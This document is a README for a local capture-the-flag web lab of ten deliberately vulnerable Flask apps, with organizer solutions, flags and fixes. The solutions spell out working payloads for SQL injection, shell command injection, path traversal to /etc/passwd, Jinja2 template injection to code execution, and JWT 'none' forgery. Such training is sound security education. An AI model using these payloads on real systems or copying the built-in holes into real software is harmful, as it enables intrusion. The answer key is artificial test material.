# CTF Web Exploitation Lab (10 Challenges)

A self-contained set of 10 beginner-to-intermediate web exploitation challenges.
Everything runs locally with **one command** using Docker Compose. Each challenge
is a tiny, intentionally-vulnerable web app on its own port.

> ⚠️ **These apps are vulnerable ON PURPOSE.** Only run them on your own machine /
> an isolated lab network. Never expose them to the public internet.

---

## Quick Start

You need **Docker** and **Docker Compose** installed.

```bash
# from inside the ctf-web/ folder
docker compose up --build
```

Then open each challenge in your browser:

| # | Challenge | URL | Category | Difficulty |
|---|-----------|-----|----------|------------|
| 01 | Source Inspector    | http://localhost:5001 | Recon / view-source     | ★☆☆☆☆ |
| 02 | Robots              | http://localhost:5002 | Recon / robots.txt      | ★☆☆☆☆ |
| 03 | Cookie Monster      | http://localhost:5003 | Client-side / cookies   | ★☆☆☆☆ |
| 04 | Secret Agent        | http://localhost:5004 | HTTP headers            | ★★☆☆☆ |
| 05 | Login Bypass        | http://localhost:5005 | SQL Injection           | ★★☆☆☆ |
| 06 | Ping Tool           | http://localhost:5006 | Command Injection       | ★★★☆☆ |
| 07 | Page Viewer         | http://localhost:5007 | Path Traversal / LFI    | ★★★☆☆ |
| 08 | Profile Viewer      | http://localhost:5008 | IDOR                    | ★★☆☆☆ |
| 09 | Greeting Card       | http://localhost:5009 | SSTI (template injection) | ★★★★☆ |
| 10 | Session Forge       | http://localhost:5010 | JWT "none" algorithm    | ★★★★☆ |

Stop everything with `Ctrl+C`, then `docker compose down`.

### Run a single challenge (without Docker)
```bash
cd challenges/05-sqli-login
pip install -r requirements.txt
python app.py     # serves on http://localhost:5000
```

---

## How this lab is built

```
ctf-web/
├── docker-compose.yml         # launches all 10 at once, ports 5001-5010
├── README.md                  # this file (challenge details + solutions)
└── challenges/
    ├── 01-source-inspector/
    │   ├── app.py             # the vulnerable web app (Flask)
    │   ├── requirements.txt
    │   └── Dockerfile
    ├── 02-robots/ ...
    └── 10-jwt-none/ ...
```

Each challenge is one small **Flask** app. The Dockerfile is identical everywhere:
it installs Flask, copies the app, and runs it on container port 5000. Compose maps
each to a unique host port. To add your own challenge, copy any folder, edit `app.py`,
and add a new service block to `docker-compose.yml`.

Every flag has the format `CEITcyber{...}`.

---

# CHALLENGE DETAILS & SOLUTIONS

Give players only the **Description** + **URL**. The **Solution** section is for you
(the organizer). Try each yourself before reading the solution.

---

## 01 — Source Inspector  ·  Recon
**Description:** "The page says there's nothing to see. Don't believe it."

**Concept:** The very first web-hacking reflex — read the raw HTML the server sends.
Secrets are often left in comments or JavaScript.

**Solution:**
1. Open http://localhost:5001
2. Right-click → *View Page Source* (or press `Ctrl+U`), or run `curl http://localhost:5001`.
3. The flag is sitting in an HTML comment:
   `<!-- TODO: remove this before launch: CEITcyber{...} -->`

**Flag:** `CEITcyber{v13w_s0urc3_1s_y0ur_fr13nd}`

**Fix:** Never ship secrets in client-delivered code. Anything the browser receives is public.

---

## 02 — Robots  ·  Recon
**Description:** "Even robots have secrets they're told to ignore."

**Concept:** `robots.txt` tells crawlers which paths to skip — which conveniently
lists paths the owner wants hidden.

**Solution:**
1. Visit http://localhost:5002/robots.txt
2. It contains `Disallow: /s3cr3t-admin-p4nel/`
3. Browse to http://localhost:5002/s3cr3t-admin-p4nel/ → flag.

**Flag:** `CEITcyber{r0b0ts_txt_r3v34ls_s3cr3ts}`

**Fix:** `robots.txt` is not a security control. Protect sensitive paths with real auth.

---

## 03 — Cookie Monster  ·  Client-side
**Description:** "You're logged in as a guest. The dashboard only trusts admins."

**Concept:** The server decides who you are based on a cookie you fully control.

**Solution:**
1. Visit http://localhost:5003 — you get a cookie `role=guest`.
2. Open DevTools → *Application/Storage → Cookies*, change `role` to `admin`
   (or `curl http://localhost:5003 --cookie "role=admin"`).
3. Reload → flag.

**Flag:** `CEITcyber{c00k13s_4r3_cl13nt_s1d3_n3v3r_trust}`

**Fix:** Never trust client-controlled data for authorization. Use signed/server-side sessions.

---

## 04 — Secret Agent  ·  HTTP headers
**Description:** "Employees send a special header to get in. The page even tells you which one."

**Concept:** Requests carry headers beyond what a browser sends by default; apps
sometimes gate access on a "secret" header.

**Solution:**
- The page hints at header `X-Secret-Access` with a value "you'd say to a bouncer".
- Send it:
  ```bash
  curl http://localhost:5004 -H "X-Secret-Access: letmein"
  ```
- (In a browser, use an extension like ModHeader.)

**Flag:** `CEITcyber{cust0m_h34d3rs_unl0ck_th3_d00r}`

**Fix:** Static "secret header" values are just passwords in disguise — trivially discoverable and replayable.

---

## 05 — Login Bypass  ·  SQL Injection
**Description:** "Log in as admin. You don't have the password."

**Concept:** User input is concatenated directly into a SQL query:
`SELECT * FROM users WHERE username='<u>' AND password='<p>'`.
Injecting SQL syntax rewrites the query's logic.

**Solution:**
- Username: `admin'-- ` (with a trailing space), Password: anything.
  The `--` comments out the password check.
- Or Username: `' OR '1'='1' -- `, Password: anything → makes the WHERE always true.
  ```bash
  curl -X POST http://localhost:5005 \
       --data-urlencode "username=admin'-- -" \
       --data-urlencode "password=x"
  ```

**Flag:** `CEITcyber{sql_1nj3ct10n_l0g1n_byp4ss_101}`

**Fix:** Use parameterized queries / prepared statements. Never build SQL by string concatenation.

---

## 06 — Ping Tool  ·  Command Injection
**Description:** "A handy network tool that pings a host you type in."

**Concept:** The app runs `ping -c 1 <host>` in a shell with your raw input. Shell
metacharacters (`;`, `|`, `&&`, `$()`) let you run extra commands.

**Solution:**
- In the host field enter: `127.0.0.1; cat /flag.txt`
  ```bash
  curl -G http://localhost:5006 --data-urlencode "host=127.0.0.1; cat /flag.txt"
  ```
- Other working payloads: `127.0.0.1 | cat /flag.txt`, `$(cat /flag.txt)`.

**Flag:** `CEITcyber{c0mm4nd_1nj3ct10n_rc3_ftw}`

**Fix:** Avoid shells. Use argument arrays (`subprocess.run(["ping","-c","1",host])`) and validate/whitelist input.

---

## 07 — Page Viewer  ·  Path Traversal / LFI
**Description:** "A simple viewer that loads pages from the server by filename."

**Concept:** The app opens `/app/pages/<file>` with no sanitization, so `../`
sequences climb out of the intended directory to read arbitrary files.

**Solution:**
- The flag is at `/flag.txt` (root). Climb up from `/app/pages/`:
  ```bash
  curl "http://localhost:5007/?file=../../flag.txt"
  ```
- Add more `../` if needed; each one goes up a directory. You can also read
  `../../etc/passwd` to prove the traversal.

**Flag:** `CEITcyber{p4th_tr4v3rs4l_d0t_dot_sl4sh}`

**Fix:** Resolve the final path and confirm it stays inside the allowed base dir; reject `..`, use a whitelist of filenames.

---

## 08 — Profile Viewer  ·  IDOR
**Description:** "You can view your own profile at id=1. Can you see the admin's?"

**Concept:** Insecure Direct Object Reference — the app serves any record by id
with no check that the record belongs to you.

**Solution:**
- Change the `id` parameter. Regular users are 1–3; the admin is a guessable
  "leet" id:
  ```bash
  curl "http://localhost:5008/?id=1337"
  ```
- (A player would enumerate ids: 1,2,3… then try 1337/admin-ish values. The
  admin's private note is the flag.)

**Flag:** `CEITcyber{1d0r_just_ch4ng3_th3_numb3r}`

**Fix:** Enforce authorization on every object access — check the record belongs to the current user.

---

## 09 — Greeting Card  ·  Server-Side Template Injection (SSTI)
**Description:** "Type your name and it greets you. Maybe it greets a bit too eagerly."

**Concept:** User input is placed directly into a Jinja2 template string, so the
server *evaluates* template expressions you submit — which leads to remote code execution.

**Solution:**
1. Confirm the injection: `?name={{7*7}}` → page shows "Hello, 49!" (math ran server-side).
2. Escalate to RCE and read the flag file. One reliable Jinja2 payload:
   ```
   {{ cycler.__init__.__globals__.os.popen('cat /flag.txt').read() }}
   ```
   URL-encoded example:
   ```bash
   curl -G http://localhost:5009 --data-urlencode \
     "name={{ cycler.__init__.__globals__.os.popen('cat /flag.txt').read() }}"
   ```

**Flag:** `CEITcyber{sst1_jinj4_2_rc3_pwn3d}`

**Fix:** Never build templates from user input. Pass user data as template *variables*, and use sandboxing/autoescaping.

---

## 10 — Session Forge  ·  JWT "none" Algorithm
**Description:** "Your session is a JWT that says you're a guest. Become admin."

**Concept:** The server trusts the `alg` field inside the token's own header. If a
token claims `alg: none`, the app skips signature verification — so you can forge
any payload.

**Solution:**
1. Visit http://localhost:5010; grab the `session` cookie (a JWT: `header.payload.signature`).
2. Decode it (base64url) — payload is `{"user":"guest","admin":false}`.
3. Forge a new token with header `{"alg":"none","typ":"JWT"}`,
   payload `{"user":"admin","admin":true}`, and an **empty** signature:
   ```bash
   FORGED=$(python3 -c "import base64,json;\
   b=lambda x:base64.urlsafe_b64encode(x).rstrip(b'=').decode();\
   print(b(json.dumps({'alg':'none','typ':'JWT'}).encode())+'.'+\
   b(json.dumps({'user':'admin','admin':True}).encode())+'.')")
   curl http://localhost:5010 --cookie "session=$FORGED"
   ```
   (Tools like jwt.io or `jwt_tool` do this too.)

**Flag:** `CEITcyber{jwt_n0n3_alg_1s_d4ng3r0us}`

**Fix:** Pin the accepted algorithm server-side; reject `none`; verify signatures with a fixed key/alg.

---

## Suggested play order (learning curve)
Recon (01, 02) → Client-side trust (03, 04, 08) → Injection (05, 06, 07) →
Advanced (09 SSTI, 10 JWT).

## Extending the lab
- **Add a scoreboard:** CTFd (https://ctfd.io) is the standard open-source platform.
  Register each flag above and point challenge descriptions at these URLs.
- **More categories to add later:** stored/reflected XSS (needs a headless "admin bot"),
  CSRF, SSRF, XXE, insecure deserialization, race conditions.
